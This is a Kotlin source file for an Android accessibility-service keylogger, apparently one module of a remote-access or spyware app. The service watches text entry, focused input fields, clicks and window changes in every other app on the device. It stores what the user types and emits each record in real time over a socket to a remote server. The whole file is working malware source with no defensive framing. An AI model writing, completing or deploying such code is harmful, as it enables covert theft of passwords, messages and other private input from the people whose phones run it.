package mr.suraj.services

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import mr.suraj.utils.Constants
import mr.suraj.utils.KeylogStorage
import org.json.JSONObject
import kotlinx.coroutines.*

class KeyloggerAccessibilityService : AccessibilityService() {

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val keylogBuffer = StringBuilder()
    private var lastPackageName = ""
    
    override fun onServiceConnected() {
        super.onServiceConnected()
        Log.d(Constants.tag, "Keylogger Accessibility Service Connected")
        
        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                    AccessibilityEvent.TYPE_VIEW_FOCUSED or
                    AccessibilityEvent.TYPE_VIEW_CLICKED or
                    AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                    AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
            
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                    AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
            notificationTimeout = 100
        }
        serviceInfo = info
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        
        try {
            val packageName = event.packageName?.toString() ?: return
            
            // Skip our own package
            if (packageName == "mr.suraj") return
            
            when (event.eventType) {
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                    handleTextChanged(event, packageName)
                }
                AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                    handleViewFocused(event, packageName)
                }
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                    handleWindowStateChanged(event, packageName)
                }
                AccessibilityEvent.TYPE_VIEW_CLICKED -> {
                    handleViewClicked(event, packageName)
                }
            }
        } catch (e: Exception) {
            Log.e(Constants.tag, "Keylogger error: ${e.message}")
        }
    }

    private fun handleTextChanged(event: AccessibilityEvent, packageName: String) {
        event.text?.forEach { charSequence ->
            val text = charSequence.toString()
            if (text.isNotEmpty()) {
                logKeystroke(packageName, event.className?.toString() ?: "Unknown", text)
            }
        }
    }

    private fun handleViewFocused(event: AccessibilityEvent, packageName: String) {
        val source = event.source ?: return
        
        try {
            val className = source.className?.toString() ?: return
            val viewId = source.viewIdResourceName ?: "no_id"
            val text = source.text?.toString() ?: ""
            
            if (className.contains("EditText", ignoreCase = true)) {
                logEvent(packageName, "Focus", className, viewId, text)
            }
        } finally {
            source.recycle()
        }
    }

    private fun handleWindowStateChanged(event: AccessibilityEvent, packageName: String) {
        if (lastPackageName != packageName) {
            lastPackageName = packageName
            val className = event.className?.toString() ?: "Unknown"
            logEvent(packageName, "WindowChange", className, "", "")
        }
    }

    private fun handleViewClicked(event: AccessibilityEvent, packageName: String) {
        val source = event.source ?: return
        
        try {
            val text = source.text?.toString() ?: ""
            val contentDescription = source.contentDescription?.toString() ?: ""
            val viewId = source.viewIdResourceName ?: "no_id"
            
            if (text.isNotEmpty() || contentDescription.isNotEmpty()) {
                logEvent(packageName, "Click", source.className?.toString() ?: "Unknown",
                    viewId, "$text | $contentDescription")
            }
        } finally {
            source.recycle()
        }
    }

    private fun logKeystroke(packageName: String, className: String, text: String) {
        scope.launch {
            try {
                val data = JSONObject().apply {
                    put("timestamp", System.currentTimeMillis())
                    put("package", packageName)
                    put("className", className)
                    put("type", "keystroke")
                    put("text", text)
                    put("dataType", "keylog")
                }
                
                // Save to local storage
                KeylogStorage.saveKeylog(this@KeyloggerAccessibilityService, data)
                
                // Send to server in real-time
                Constants.socket?.emit("usrData", data)
                Log.d(Constants.tag, "Keylog: $packageName - $text")
            } catch (e: Exception) {
                Log.e(Constants.tag, "Failed to send keylog: ${e.message}")
            }
        }
    }

    private fun logEvent(packageName: String, eventType: String, className: String, 
                        viewId: String, content: String) {
        scope.launch {
            try {
                val data = JSONObject().apply {
                    put("timestamp", System.currentTimeMillis())
                    put("package", packageName)
                    put("className", className)
                    put("viewId", viewId)
                    put("type", eventType)
                    put("content", content)
                    put("dataType", "keylog")
                }
                
                // Save to local storage
                KeylogStorage.saveKeylog(this@KeyloggerAccessibilityService, data)
                
                // Send to server in real-time
                Constants.socket?.emit("usrData", data)
            } catch (e: Exception) {
                Log.e(Constants.tag, "Failed to send event log: ${e.message}")
            }
        }
    }

    override fun onInterrupt() {
        Log.d(Constants.tag, "Keylogger Accessibility Service Interrupted")
    }

    override fun onDestroy() {
        super.onDestroy()
        scope.cancel()
        Log.d(Constants.tag, "Keylogger Accessibility Service Destroyed")
    }
}
